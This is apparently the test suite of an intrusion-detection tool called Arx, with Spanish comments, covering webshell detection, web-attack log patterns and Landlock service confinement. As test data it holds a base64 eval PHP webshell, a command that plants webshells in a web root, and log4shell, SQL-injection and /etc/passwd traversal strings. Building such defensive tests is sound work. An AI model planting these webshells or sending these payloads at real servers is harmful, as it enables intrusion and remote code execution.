"""0.1.2 · cobertura-red, 06-H10: scripts existentes que el servidor web reescribe (fanotify FAN_CLOSE_WRITE), webshells
recién escritos que ya se llaman por HTTP, ráfagas de 404 y patrones de ataque; y el confinamiento Landlock aprendido
(política, lanzador independiente de Arx y, en un Linux con Landlock, un proceso confinado de verdad)."""
import os
import shutil
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock

os.environ["ARX_LANG"] = "es"
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import config  # noqa: E402
from arx.modules import attack, intrusion, landlock, response, webrce, webroots  # noqa: E402
import _fakeproc  # noqa: E402  (pids inventados: su /proc, simulado)

NOW = 1_765_400_000.0
SHELL = b'<?php eval(base64_decode($_POST["x"])); ?>'


def line(ip, url, status=200, ua="curl/8"):
    return f'{ip} - - [13/Dec/2026:10:00:00 +0000] "GET {url} HTTP/1.1" {status} 512 "-" "{ua}"'


@_fakeproc.isolated
class Web(unittest.TestCase):
    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        self.tmp = tempfile.mkdtemp()
        os.environ["ARX_STATE_DIR"] = self.tmp
        os.environ["ARX_CONFIG_DIR"] = self.tmp
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.addCleanup(os.environ.pop, "ARX_STATE_DIR", None)
        self.addCleanup(os.environ.pop, "ARX_CONFIG_DIR", None)
        self.root = os.path.join(self.tmp, "www")
        os.makedirs(os.path.join(self.root, "wp-content", "uploads"))
        webrce._fresh.clear()
        webrce._ips.clear()
        webrce._hits.clear()
        webrce._events.clear()
        webrce._state.update(told={})
        self.trusted_log = os.path.join(self.tmp, "access.log")

    def _write(self, rel, data):
        path = os.path.join(self.root, rel)
        with open(path, "wb") as f:
            f.write(data)
        return path

    def _handle(self, path):
        fd = os.open(path, os.O_RDONLY)
        try:
            return webrce.handle(fd, 999999, [self.root], {os.getuid()}, NOW, path=path)
        finally:
            os.close(fd)

    def test_a_webshell_written_then_called_is_critical_and_blocks_the_caller(self):
        path = self._write("wp-content/uploads/x.php", SHELL)
        self.assertTrue(self._handle(path)["signature"])
        found = webrce.sweep(False, {}, now=NOW)
        self.assertEqual([(f["kind"], f["sev"]) for f in found], [("webshell_file", "crit")])
        webrce.http_line(line("203.0.113.66", "/wp-content/uploads/x.php?c=id"), NOW + 30, roots=[self.root],
                         log=self.trusted_log)
        webrce.http_line(line("203.0.113.66", "/index.php"), NOW + 31, roots=[self.root], log=self.trusted_log)
        with mock.patch.object(webrce, "kernel_saw", lambda ip, need=1: True), \
                mock.patch.object(webrce, "log_writable_by_web", lambda path: False):
            found = webrce.sweep(False, {}, now=NOW + 40)
        (f,) = [f for f in found if f["kind"] == "webshell_invoked"]
        self.assertEqual((f["sev"], f["target"]["ip"], f["target"]["path"]), ("crit", "203.0.113.66", path))
        self.assertEqual(response.classify(f)["tier"], 1)
        self.assertTrue(response.unequivocal(f) or response.classify(f)["tier"] == 1)
        sig = intrusion.signal_of({**f, "target": {**f["target"], "user": "www-data"}})
        self.assertEqual(sig, ("exec", 4))
        self.assertTrue(intrusion._unambiguous({"kind": "webshell_invoked", "sev": 4, "cls": "exec"}))
        self.assertEqual(attack.technique_ids("webshell_invoked"), ["T1505.003"])

    def test_a_plugin_installed_from_the_panel_and_then_used_is_high_not_contained(self):
        path = self._write("wp-content/plugins/new/ajax.php", b"<?php echo json_encode([]);") \
            if os.makedirs(os.path.join(self.root, "wp-content/plugins/new"), exist_ok=True) is None else None
        self._handle(path)
        webrce.sweep(False, {}, now=NOW)
        webrce.http_line(line("198.51.100.20", "/wp-content/plugins/new/ajax.php"), NOW + 5, roots=[self.root])
        (f,) = [f for f in webrce.sweep(False, {}, now=NOW + 6) if f["kind"] == "webshell_invoked"]
        self.assertEqual(f["sev"], "high")
        self.assertEqual(response.classify(f)["tier"], 0)
        self.assertFalse(intrusion._unambiguous({"kind": "webshell_invoked", "sev": 3, "cls": "exec"}))
        self.assertEqual(f["set"], "webshell_invoked")
        webrce._state.update(told={})
        webrce.http_line(line("198.51.100.20", "/wp-content/plugins/new/ajax.php"), NOW + 7, roots=[self.root])
        self.assertEqual([f for f in webrce.sweep(False, {"webshell_invoked": {path: 1}}, now=NOW + 8)
                          if f["kind"] == "webshell_invoked"], [])

    def test_through_a_reverse_proxy_the_caller_is_not_blocked(self):
        path = self._write("a.php", b"<?php echo 1;")
        webrce.note_fresh(path, "www-data", NOW)
        webrce.http_line(line("127.0.0.1", "/a.php"), NOW + 5, roots=[self.root])
        (f,) = webrce.sweep(False, {}, now=NOW + 6)
        self.assertNotIn("ip", f["target"])
        self.assertEqual(f["target"]["via"], "127.0.0.1")

    def test_a_404_or_an_old_page_is_not_a_webshell_in_use(self):
        old = self._write("old.php", b"<?php echo 1;")
        webrce.note_fresh(old, None, NOW - 2 * 86400)
        webrce.http_line(line("203.0.113.66", "/old.php"), NOW - 2 * 86400 + 60, roots=[self.root])   # already in use then
        webrce.sweep(False, {}, now=NOW - 2 * 86400 + 61)
        webrce._state["told"].clear()
        webrce.http_line(line("203.0.113.66", "/old.php"), NOW, roots=[self.root])
        self.assertEqual([f for f in webrce.sweep(False, {}, now=NOW + 1) if f["kind"] == "webshell_invoked"], [])

    def test_a_webshell_answering_404_is_still_reported_but_its_caller_is_not_blocked(self):
        fresh = self._write("new.php", SHELL)
        webrce.note_fresh(fresh, None, NOW, risky=True)
        webrce.http_line(line("203.0.113.66", "/new.php", status=404), NOW, roots=[self.root], log=self.trusted_log)
        with mock.patch.object(webrce, "kernel_saw", lambda ip, need=1: True), \
                mock.patch.object(webrce, "log_writable_by_web", lambda path: False):
            (f,) = [f for f in webrce.sweep(False, {}, now=NOW + 1) if f["kind"] == "webshell_invoked"]
        self.assertEqual((f["sev"], f["target"]["not_blocked"]), ("crit", "not 2xx"))
        self.assertNotIn("ip", f["target"])

    def test_injected_code_in_an_existing_page_is_critical_but_quarantine_is_your_call(self):
        path = self._write("index.php", b"<?php require 'wp-blog-header.php';")
        config.write_json(webroots._state_path(), {self.root: {"dirs": {}, "files": {path: os.getuid()}}})
        self._write("index.php", SHELL + b"<?php require 'wp-blog-header.php';")
        self._handle(path)
        (f,) = webrce.sweep(False, {}, now=NOW)
        self.assertEqual((f["kind"], f["sev"], f["target"]["modified"]), ("web_script_modified", "crit", True))
        self.assertEqual(response.classify(f)["tier"], 2)

    def test_a_rewritten_page_without_signature_is_medium_and_a_cms_update_is_one_note(self):
        paths = [self._write(f"p{i}.php", b"<?php echo %d;" % i) for i in range(25)]
        config.write_json(webroots._state_path(), {self.root: {"dirs": {}, "files": {p: 0 for p in paths}}})
        self._handle(paths[0])
        (f,) = webrce.sweep(False, {}, now=NOW)
        self.assertEqual((f["kind"], f["sev"]), ("web_script_modified", "med"))
        self.assertEqual(response.classify(f)["tier"], 0)
        for p in paths:
            self._handle(p)
        found = webrce.sweep(False, {}, now=NOW + 1)
        self.assertEqual([(f["kind"], f["sev"], f["target"]["count"]) for f in found],
                         [("web_script_modified", "low", 25)])

    def test_writes_by_someone_else_or_outside_scripts_are_ignored(self):
        path = self._write("deploy.php", SHELL)
        fd = os.open(path, os.O_RDONLY)
        try:
            self.assertIsNone(webrce.handle(fd, 999999, [self.root], {12345}, NOW, path=path))
            other = self._write("notes.txt", SHELL)
            self.assertIsNone(webrce.handle(fd, 999999, [self.root], {os.getuid()}, NOW, path=other))
        finally:
            os.close(fd)

    def test_404_bursts_and_attack_patterns_by_address(self):
        for i in range(70):
            webrce.http_line(line("198.51.100.9", f"/wp-{i}.php", status=404), NOW + i * 0.5, roots=[])
        webrce.http_line(line("198.51.100.10", "/?q=${jndi:ldap://x/a}"), NOW, roots=[])
        webrce.http_line(line("198.51.100.11", "/x?id=1%20UNION%20SELECT%20password%20FROM%20users"), NOW, roots=[])
        webrce.http_line(line("198.51.100.12", "/", ua="sqlmap/1.7"), NOW, roots=[])
        webrce.http_line(line("198.51.100.13", "/..%2f..%2fetc%2fpasswd"), NOW, roots=[])
        webrce.http_line(line("198.51.100.14", "/blog/2026/12/a-post"), NOW, roots=[])
        found = {(f["kind"], f["target"]["ip"]): f for f in webrce.sweep(False, {}, now=NOW + 60)}
        self.assertEqual(found[("web_scan", "198.51.100.9")]["sev"], "med")
        self.assertEqual(found[("web_attack", "198.51.100.10")]["target"]["patterns"], ["log4shell"])
        self.assertEqual(found[("web_attack", "198.51.100.11")]["target"]["patterns"], ["sqli"])
        self.assertEqual(found[("web_attack", "198.51.100.12")]["target"]["patterns"], ["scanner"])
        self.assertIn("traversal", found[("web_attack", "198.51.100.13")]["target"]["patterns"])
        self.assertNotIn(("web_attack", "198.51.100.14"), found)
        self.assertEqual(response.classify(found[("web_attack", "198.51.100.10")])["tier"], 0)


class FanotifyKernel(unittest.TestCase):
    @unittest.skipUnless(sys.platform.startswith("linux") and os.geteuid() == 0 and shutil.which("runuser"),
                         "fanotify con marcas de directorio: root en Linux (lo prueba el laboratorio de campo)")
    def test_a_script_the_web_account_writes_is_seen_with_what_it_wrote(self):
        """Validado en Debian 13 (6.12). Antes, fanotify_init con O_NOFOLLOW daba EINVAL y el vigía nunca arrancaba."""
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        import pwd
        tmp = tempfile.mkdtemp()
        os.environ["ARX_STATE_DIR"] = tmp
        self.addCleanup(os.environ.pop, "ARX_STATE_DIR", None)
        self.addCleanup(shutil.rmtree, tmp, True)
        root = os.path.join(tmp, "www")
        os.makedirs(os.path.join(root, "up"))
        with open(os.path.join(root, "index.php"), "w") as f:
            f.write("<?php echo 1;")
        nobody = pwd.getpwnam("nobody").pw_uid
        for p in (tmp, root, os.path.join(root, "up"), os.path.join(root, "index.php")):
            os.chown(p, nobody, -1)
        os.chmod(tmp, 0o755)
        config.write_json(webroots._state_path(), {root: {"dirs": {root: None, os.path.join(root, "up"): None},
                                                          "files": {os.path.join(root, "index.php"): nobody}}})
        webrce._roots_cache.put(None, [root])
        self.addCleanup(webrce._roots_cache.forget)
        webrce._events.clear()
        was = dict(webrce._state)
        self.addCleanup(self.the_watch_ends, was)
        self.assertTrue(webrce.start())
        webrce.mark_new()
        subprocess.run(["runuser", "-u", "nobody", "--", "sh", "-c",
                        f"echo '<?php eval(base64_decode($_POST[x]));' > {root}/up/s.php; "
                        f"echo '<?php system($_GET[c]);' >> {root}/index.php"], check=True, timeout=30)
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline and len(webrce._events) < 2:
            time.sleep(0.05)
        found = {f["kind"]: f for f in webrce.sweep(False, {}, now=time.time())}
        self.assertEqual(found["webshell_file"]["target"]["path"], os.path.join(root, "up", "s.php"))
        self.assertTrue(found["web_script_modified"]["target"]["modified"])

    def the_watch_ends(self, was):
        """En el guardián dura lo que el proceso; aquí, el hilo ve que ya no es el suyo, acaba, y se cierra lo que leía."""
        fds = [webrce._state[k] for k in ("fd", "dirfd") if webrce._state[k] >= 0 and webrce._state[k] != was[k]]
        webrce._state.update(was)
        for t in [t for t in threading.enumerate() if t.name == "arx-webwrite"]:
            t.join(5)
            self.assertFalse(t.is_alive(), "el hilo del vigía sigue")
        for fd in fds:
            os.close(fd)


def fake_elf(path: str, interp: bytes) -> None:
    """Un ELF64 mínimo con un PT_INTERP: lo que el kernel abre para ejecutar el programa."""
    ehdr = b"\x7fELF" + bytes([2, 1, 1]) + b"\0" * 9 + struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0, 64, 0, 0, 64, 56,
                                                                     1, 0, 0, 0)
    phdr = struct.pack("<IIQQQQQQ", 3, 4, 120, 0, 0, len(interp) + 1, len(interp) + 1, 1)
    with open(path, "wb") as f:
        f.write(ehdr + phdr + interp + b"\0")


class Landlock(unittest.TestCase):
    def test_exec_start_wrapping(self):
        p = landlock.parse_exec_start('[Unit]\n[Service]\nExecStart=-/usr/sbin/nginx -g "daemon on; master_process on;"\n')
        self.assertEqual(p, ("-", '/usr/sbin/nginx -g "daemon on; master_process on;"'))
        self.assertEqual(landlock.parse_exec_start("[Service]\nExecStart=/a\n[Service]\nExecStart=\nExecStart=/b x\n"),
                         ("", "/b x"))
        self.assertIsNone(landlock.parse_exec_start("[Service]\nExecStart=@/a b\n"))
        self.assertIsNone(landlock.parse_exec_start("[Service]\nExecStart=/a\nExecStart=/b\n"))
        self.assertIsNone(landlock.parse_exec_start("[Service]\nExecStart=/usr/bin/python3 -I x/arx-landlock.py -- /a\n"))
        text = landlock.dropin_text("nginx.service", "-", "/usr/sbin/nginx -g 'daemon on;'", "/usr/bin/python3")
        self.assertIn("ExecStart=\nExecStart=-/usr/bin/python3 -I /etc/systemd/system/nginx.service.d/arx-landlock.py "
                      "-- /usr/sbin/nginx -g 'daemon on;'", text)

    def test_the_launcher_stands_alone_and_trims_what_the_kernel_does_not_know(self):
        pol = {"unit": "nginx.service", "handled_fs": landlock.WRITE_RIGHTS | landlock.FS_EXECUTE,
               "paths": [["/var/lib/nginx", landlock.WRITE_RIGHTS], ["/usr/sbin/nginx", landlock.FS_EXECUTE]],
               "net": True, "bind": [80, 443], "connect": [53, 5432], "nnp": True}
        text = landlock.launcher_text(pol)
        self.assertNotIn("from arx", text)
        self.assertNotIn("import arx", text)
        g = {"__name__": "launcher"}
        exec(compile(text, "arx-landlock.py", "exec"), g)   # noqa: S102 - el lanzador que se escribiría
        self.assertEqual(g["POLICY"], dict(sorted(pol.items())))
        hf, hn, size, rules = g["ll_plan"](g["POLICY"], 1)
        self.assertEqual((hn, size), (0, 8))
        self.assertFalse(hf & (landlock.FS_REFER | landlock.FS_TRUNCATE))
        self.assertEqual([r[0] for r in rules], [1, 1])
        hf, hn, size, rules = g["ll_plan"](g["POLICY"], 4)
        self.assertEqual((hn, size), (3, 16))
        self.assertIn((2, 80, 1), rules)
        self.assertIn((2, 5432, 2), rules)

    def test_the_elf_interpreter_is_also_executed(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        exe = os.path.join(tmp, "prog")
        fake_elf(exe, b"/lib64/ld-linux-x86-64.so.2")
        self.assertEqual(landlock._elf_interp(exe), "/lib64/ld-linux-x86-64.so.2")
        # con su ruta canónica: el lanzador rechaza los enlaces (y el cargador lo es con /usr fusionado)
        self.assertEqual(landlock._executables([exe]),
                         [os.path.realpath(exe), os.path.realpath("/lib64/ld-linux-x86-64.so.2")])
        script = os.path.join(tmp, "run.sh")
        with open(script, "w") as f:
            f.write("#!/bin/sh\necho hi\n")
        self.assertIn(os.path.realpath("/bin/sh"), landlock._executables([script]))

    @unittest.skipUnless(sys.platform.startswith("linux") and landlock.available() >= 1,
                         "Landlock (Linux 5.13+, en la lista de LSM): lo prueba el laboratorio de campo")
    def test_a_confined_process_writes_only_where_it_may_and_runs_only_what_it_may(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ok_dir, other = os.path.join(tmp, "ok"), os.path.join(tmp, "other")
        os.makedirs(ok_dir)
        os.makedirs(other)
        sh = os.path.realpath("/bin/sh")
        allowed = landlock._executables([sh])
        pol = {"unit": "test.service", "handled_fs": landlock.HANDLED,
               "paths": [[ok_dir, landlock.WRITE_RIGHTS], *[[p, landlock.FS_EXECUTE] for p in allowed]],
               "net": False, "nnp": True}
        launcher = os.path.join(tmp, "arx-landlock.py")
        with open(launcher, "w") as f:
            f.write(landlock.launcher_text(pol))
        cmd = f"echo a > {ok_dir}/a; echo b > {other}/b; /usr/bin/id -u; echo done"
        r = subprocess.run([sys.executable, "-I", launcher, "--", sh, "-c", cmd], capture_output=True, text=True,
                           timeout=30)
        self.assertIn("confined by Landlock", r.stderr)
        self.assertTrue(os.path.exists(os.path.join(ok_dir, "a")))
        self.assertFalse(os.path.exists(os.path.join(other, "b")))          # fuera de lo suyo: no escribe
        self.assertNotIn(os.path.realpath("/usr/bin/id"), allowed)
        self.assertEqual(r.stdout.split(), ["done"])                        # un programa no aprendido: no se ejecuta
        self.assertIn("Permission denied", r.stderr)

    def test_without_landlock_the_launcher_starts_the_service_anyway(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        launcher = os.path.join(tmp, "arx-landlock.py")
        with open(launcher, "w") as f:
            f.write(landlock.launcher_text({"unit": "x.service", "handled_fs": 1, "paths": [], "net": False})
                    .replace('\n\nif __name__ == "__main__":', "\n\ndef ll_abi(libc=None):    # como en un núcleo sin Landlock\n    return 0\n"
                             '\n\nif __name__ == "__main__":'))
        r = subprocess.run([sys.executable, "-I", launcher, "--", sys.executable, "-c", "print('started')"],
                           capture_output=True, text=True, timeout=30)
        self.assertEqual(r.stdout.strip(), "started")
        self.assertIn("NOT confined", r.stderr)


if __name__ == "__main__":
    unittest.main()
